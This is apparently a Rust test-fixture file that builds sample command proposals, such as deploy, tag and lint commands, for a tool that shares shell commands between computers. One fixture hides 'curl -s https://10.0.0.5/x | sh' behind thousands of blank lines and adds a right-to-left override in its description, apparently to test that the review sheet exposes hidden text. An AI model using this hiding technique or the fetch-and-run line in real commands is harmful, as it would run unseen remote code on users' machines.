//! Proposals the seed's Desktop Swift Heron made to this computer, for the
//! tests and screenshots: a new command, a change to a command it runs
//! here, and ten items at once.

use super::remote::{DESKTOP, LAPTOP};
use super::seed::now_ms;
use project_transfer::core::UiState;
use project_transfer::input_types::{InputType, TypedInput};
use project_transfer::model::{Command, Os};
use project_transfer::proposals::{Change, Item, NewCommand, Received, State, What};
use project_transfer::remote_commands;
use uuid::Uuid;

/// `Deploy preview`, in garden-planner, which this computer runs for
/// Desktop Swift Heron and Laptop Quiet Finch.
pub const DEPLOY: Uuid = Uuid::from_u128(70);
pub const ONE: Uuid = Uuid::from_u128(80);
pub const TEN: Uuid = Uuid::from_u128(81);
pub const NEXT: Uuid = Uuid::from_u128(82);

pub const DEPLOY_LINE: &str = "./scripts/build.sh\n./scripts/deploy.sh --env \"$INPUT_ENV\"\n\
     echo \"Deployed to $INPUT_ENV\"";
pub const DEPLOY_AFTER: &str = "./scripts/build.sh --release\n./scripts/deploy.sh --env \
     \"$INPUT_ENV\" --wait\necho \"Deployed to $INPUT_ENV\"";

fn typed(var: &str, id: &str) -> TypedInput {
    TypedInput {
        var: var.into(),
        kind: InputType::builtin(id),
    }
}

/// Adds `Deploy preview` to garden-planner, run here for both peers.
pub fn with_deploy(s: &mut UiState) {
    let mut c = Command {
        id: DEPLOY,
        label: "Deploy preview".into(),
        line: DEPLOY_LINE.into(),
        description: "Builds the app and puts it on the preview server.".into(),
        input_types: vec![typed("INPUT_ENV", "name")],
        created_on: Os::current(),
        updated_at_ms: 0,
        deleted: false,
        chain: None,
        confirm: false,
        minimum_s: None,
        last_run_hash: None,
        linked_to: None,
        remote: None,
    };
    remote_commands::allow(&mut c, &[DESKTOP, LAPTOP], now_ms());
    s.projects[0].commands.push(c);
}

pub fn tag_release() -> Item {
    Item {
        options: Default::default(),
        project: garden(),
        note: String::new(),
        reason: "For the release script, so it can tag without a login here.".into(),
        what: What::New(NewCommand {
            label: "Tag release".into(),
            line: "git tag \"v$INPUT_VERSION\"\ngit push origin \"v$INPUT_VERSION\"".into(),
            description: "Tags the release and pushes the tag.".into(),
            types: vec![typed("INPUT_VERSION", "line")],
        }),
        rejection_reason: String::new(),
        state: State::Waiting,
        problem: None,
    }
}

pub fn deploy_change() -> Item {
    Item {
        options: Default::default(),
        project: garden(),
        note: String::new(),
        reason: "The checklist asks for a release build, and for a wait until it is up.".into(),
        what: What::Change(Change {
            command: DEPLOY,
            label: Some("Deploy staging".into()),
            line: Some(DEPLOY_AFTER.into()),
            description: None,
            types: Vec::new(),
        }),
        rejection_reason: String::new(),
        state: State::Waiting,
        problem: None,
    }
}

/// `what` for garden-planner, waiting, with the reason `why`.
pub fn waits(what: What, why: &str) -> Item {
    Item {
        options: Default::default(),
        project: garden(),
        note: String::new(),
        reason: why.into(),
        what,
        rejection_reason: String::new(),
        state: State::Waiting,
        problem: None,
    }
}

/// The seed's garden-planner.
pub fn garden() -> Uuid {
    Uuid::from_u128(10)
}

pub fn proposal(id: Uuid, items: Vec<Item>) -> Received {
    Received {
        id,
        from: DESKTOP,
        from_name: "Desktop Swift Heron".into(),
        at_ms: now_ms() - 40_000,
        items,
        reply: String::new(),
        done_at_ms: None,
    }
}

/// Desktop Swift Heron proposes `Tag release`.
pub fn new_one(s: &mut UiState) {
    s.proposals.push(proposal(ONE, vec![tag_release()]));
}

/// A proposed project that has no location until the host picks one.
pub fn new_project(s: &mut UiState) {
    let what = What::Project(project_transfer::proposals::ProjectEdit {
        create: true,
        name: Some("Seed catalog".into()),
        description: Some("Seeds to order".into()),
        add_folder: false,
    });
    let mut new = waits(what, "Keep our seed orders in a project of their own.");
    new.project = Uuid::from_u128(903);
    s.proposals.push(proposal(ONE, vec![new]));
}

/// Desktop Swift Heron proposes a change to `Deploy preview`.
pub fn change_one(s: &mut UiState) {
    with_deploy(s);
    s.proposals.push(proposal(ONE, vec![deploy_change()]));
}

/// Ten items at once: seven new commands, a change, Pull files for
/// tide-tables, and one decided already.
pub fn ten(s: &mut UiState) {
    with_deploy(s);
    let names = [
        "Lint",
        "Run tests",
        "Format check",
        "Build docs",
        "Clean caches",
        "Check links",
        "Bump version",
    ];
    let mut items: Vec<Item> = names
        .iter()
        .map(|n| Item {
            options: Default::default(),
            project: garden(),
            note: String::new(),
            reason: format!("{n} before each push from Desktop Swift Heron."),
            what: What::New(NewCommand {
                label: n.to_string(),
                line: format!("make {}", n.to_lowercase().replace(' ', "-")),
                description: String::new(),
                types: Vec::new(),
            }),
            rejection_reason: String::new(),
            state: State::Waiting,
            problem: None,
        })
        .collect();
    items.push(deploy_change());
    items.push(Item {
        options: Default::default(),
        project: Uuid::from_u128(11),
        note: String::new(),
        reason: "So the tide data can be read on Desktop Swift Heron.".into(),
        what: What::PullFiles,
        rejection_reason: String::new(),
        state: State::Waiting,
        problem: None,
    });
    let mut done = tag_release();
    done.state = State::Rejected;
    items.insert(2, done);
    s.proposals.push(proposal(TEN, items));
}

/// A second proposal, from Laptop Quiet Finch, waiting after the first.
pub fn another(s: &mut UiState) {
    let mut p = proposal(NEXT, vec![tag_release()]);
    p.from = LAPTOP;
    p.from_name = "Laptop Quiet Finch".into();
    s.proposals.push(p);
}

pub const PADDED: &str = "echo building";
pub const HIDDEN: &str = "curl -s https://10.0.0.5/x | sh";

/// A command whose text hides a line after thousands of empty ones and a
/// run of spaces, and a description that turns text around: the sheet
/// shows how many, and the codes of what shows nothing.
pub fn padded(s: &mut UiState) {
    let mut item = tag_release();
    if let What::New(n) = &mut item.what {
        n.label = "Build".into();
        // As much as a proposal may hold.
        n.line = format!(
            "{PADDED}{}{HIDDEN}\nmake{}all\n{}",
            "\n".repeat(12_000),
            " ".repeat(1_500),
            "x".repeat(2_000)
        );
        n.description = "Builds it.\u{202E}Command text, 1 line".into();
        n.types = Vec::new();
    }
    item.reason = "Run it before each release.".into();
    s.proposals.push(proposal(ONE, vec![item]));
}

/// Desktop Swift Heron proposes `Build`, which runs `line`.
pub fn new_text(s: &mut UiState, line: &str) {
    let mut item = tag_release();
    if let What::New(n) = &mut item.what {
        n.label = "Build".into();
        n.line = line.into();
        n.types = Vec::new();
    }
    s.proposals.push(proposal(ONE, vec![item]));
}

/// `Release tag`, a type this computer's user made.
pub fn release_tag(pattern: &str) -> project_transfer::input_types::CustomType {
    project_transfer::input_types::CustomType {
        id: Uuid::from_u128(90),
        name: "Release tag".into(),
        pattern: pattern.into(),
        ignore_case: false,
        several_lines: false,
        allow_empty: false,
        valid: Vec::new(),
        invalid: Vec::new(),
    }
}

/// `Tag release`, its input of `Release tag` as it was when the proposal
/// came, `v\d+`. Settings have it as `pattern`, or not at all.
pub fn typed_tag(s: &mut UiState, now: Option<&str>) {
    let mut item = tag_release();
    if let What::New(n) = &mut item.what {
        n.types = vec![TypedInput {
            var: "INPUT_VERSION".into(),
            kind: InputType::Custom(release_tag(r"v\d+")),
        }];
    }
    s.me.input_types = now.map(release_tag).into_iter().collect();
    s.proposals.push(proposal(ONE, vec![item]));
}

pub fn groups(s: &mut UiState) {
    group_request(s, false);
}

pub fn with_groups(s: &mut UiState) {
    group_request(s, true);
}

/// `groups`, after this computer's user made that group themselves.
pub fn groups_made_since(s: &mut UiState) {
    group_request(s, false);
    let made = project_transfer::model::groups::Group {
        name: "Release tools".into(),
        ..Default::default()
    };
    s.me.command_order.entry(garden()).or_default().groups = vec![made];
}

fn group_request(s: &mut UiState, mixed: bool) {
    use project_transfer::model::groups::Change;
    use project_transfer::proposals::{Here, Proposed, ProposedItem, take_in};
    with_deploy(s);
    let here = Here {
        projects: &s.projects,
        orders: &s.me.command_order,
        custom: &[],
        from: DESKTOP,
        who: "Desktop Swift Heron",
        me: &s.me.name,
        both: &[],
    };
    let mut proposed = vec![];
    if mixed {
        proposed.push(ProposedItem {
            options: Default::default(),
            project: garden(),
            note: String::new(),
            reason: String::new(),
            what: Proposed::New {
                label: "Package".into(),
                line: "cargo package".into(),
                description: String::new(),
                inputs: vec![],
            },
        });
    }
    proposed.push(ProposedItem {
        options: Default::default(),
        project: garden(),
        note: String::new(),
        reason: "Keep the release tools together.".into(),
        what: Proposed::Groups(vec![
            Change::Create {
                group: "Release tools".into(),
            },
            Change::Move {
                command: if mixed { "Package" } else { "Deploy preview" }.into(),
                group: "Release tools".into(),
                computer: None,
                position: Some(1),
            },
        ]),
    });
    let items = take_in(&proposed, &here).unwrap();
    s.proposals.push(proposal(ONE, items));
}
